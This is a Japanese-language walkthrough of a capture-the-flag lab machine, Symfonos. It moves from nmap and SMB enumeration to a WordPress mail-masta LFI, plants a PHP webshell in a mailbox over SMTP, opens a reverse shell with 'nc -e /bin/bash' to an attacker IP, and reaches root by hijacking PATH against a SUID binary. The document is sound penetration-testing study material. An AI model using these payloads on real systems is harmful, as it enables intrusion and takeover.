## 前提
### 事前知識
  - [SMTPとPOP,IMAP](https://www.youtube.com/watch?v=1WwvIgqDMYI&t=1s)
  - [smb](https://www.youtube.com/watch?v=7tJ95hTGfwg)
### 論点
- SMTPにwebshellを設置してreverse-shell
- パスハイジャック
### keyword
- wpscan,smb,exploit,webshell,
### 参考
- smtp マスタリングTCP/IP cf309
## 攻略

- nmap
  - 22,25,80
  - 139,445はsamba
  - domain nameが`symfonos.local`だとわかる
  - smtp(25)があるので、メールサービスがあるかもしれない
  - `sudo nmap --script vuln -p22,25,80,139,445 $IP | tee nmap-script.log`
    - smtp(25),smb(445)に脆弱性があることがわかる
- ドメインネームを設定する
  - `192.168.56.161 symfonos.local`
- smbを調べる
  - enum4linuxはsmbプロトコルを調べるコマンド
  - `enum4linux $IP`または`enum4linux symfonos.local`でもいい
  - \helios,\anonyumous　この２つのフォルダが見つかる。これはバックスラッシュになってるがなぜか？

- webサイト(80)を見る
  - サイトやhtmlソースには何もなし

- smbclientでsmbに接続する
  - `smbclient //$IP/anonymous`
  - helpでわからないコマンドは探す
  - `get attention.txt`
  - 取得したファイルを見るとパスワードがある
  - `quit`
  - `smbclient //$IP/helios -U helios`
  - パスワードは`qwerty`
  - `get research.txt`
  - `get todo.txt`
- `/h3l105`というパスが見つかるので、見るとサイトが読みにくいので、ソースを見てドメインネームを設定する。wordpressであることがわかる

- `wpscan --url http://symfonos.local/h3l105/ -e ap`
  - mail-mastaというpluginが見つかる。これには脆弱性があるexploitdbで探索するとLFIができることがわかる
  - `http://symfonos.local/h3l105/wp-content/plugins/mail-masta/inc/campaign/count_of_send.php?pl=/etc/passwd`これをmemo.txtに貼っておく
  - `cat memo.txt`で開けて、右クリックしてopen linkを押すと/etc/passwdが見れる
- (追記)wordpressをmsfconsoleのscanner/http/wordpress_scannerでもやっても何も出ない
- どうするか?
  - smtpからwebshellを置いて、LFIを利用してreverse-shellをする 

- SMTPにwebshellを置く
  - 入力は基本は大文字でもいいが、小文字でも大丈夫
  - 250,354などの数字はコンピュータから返ってくるもの。マスタリングTCP/IPのcf309に詳しい
  - `rcpt to:Helios`はHeliosにメールを送るって意味。ここで架空のユーザ名など入れるとわかるが、エラーになる。ここで指定したユーザのフォルダにメールは書かれる
  - dataコマンドでメールの本文を本来書くが、ここでweb-shellを書く。`.`で本文を修了できる
```
nc $IP 25
250 symfonos.localdomain ESMTP Postfix (Debian/GNU)
mail from: 適当でいい
250 2.1.0 Ok
rcpt to: Helios
250 2.1.5 Ok
data
354 End data with <CR><LF>.<CR><LF>
<?php echo system($_GET['cmd']); ?>
.
250 2.0.0 Ok: queued as 2CDE3C00DBF
quit
221 2.0.0 Bye
Connection closed by foreign host
```

- reverse-shellでコマンドのテストをする
  - さっきのメモを次のように書き換える
  - `http://symfonos.local/h3l105/wp-content/plugins/mail-masta/inc/campaign/count_of_send.php?pl=/var/mail/helios&cmd=`
  - これでwebshellが実行できる。テストでlsコマンドを実行してみる

- reverse-shellで待受をする
  - `nc -nlvp 9001`
  - さっきのメモを次のように書き換える
  - `http://symfonos.local/h3l105/wp-content/plugins/mail-masta/inc/campaign/count_of_send.php?pl=/var/mail/helios&cmd=`
  - これでwebshellが実行できる。テストでlsコマンドを実行してみる
  - `nc -e /bin/bash 192.168.56.104 9001`をurlencodeしたものをcmdの後につける
  - `cat memo.txt`を開いて、urlのところを右クリックしてopen linkを押す
- 対話型シェルにする
  - heliosになる 
- `sudo -l` sudoのコマンドがないと出る
- suid
  - `find / -perm -u=s -type f 2>/dev/null`
  - `/opt/statuscheck`が見つかる。ちなみにpkexecはない
  - ファイルをParrotにダウンロードする
- `ps aux`
  - 特に何も見つからない。pspyを使うが、しばらく待っても何も出てこない
- file分析
  - 内部でcurlが呼ばれているのがわかる 

- PATHハイジャックする
  - `chmod 4777`の4はpermissionにsをつける 

```
cd /tmp
touch curl
echo '/bin/sh' > curl
chmod 4777 curl
export PATH=/tmp:$PATH
/opt/statuscheck
```

- rootになる
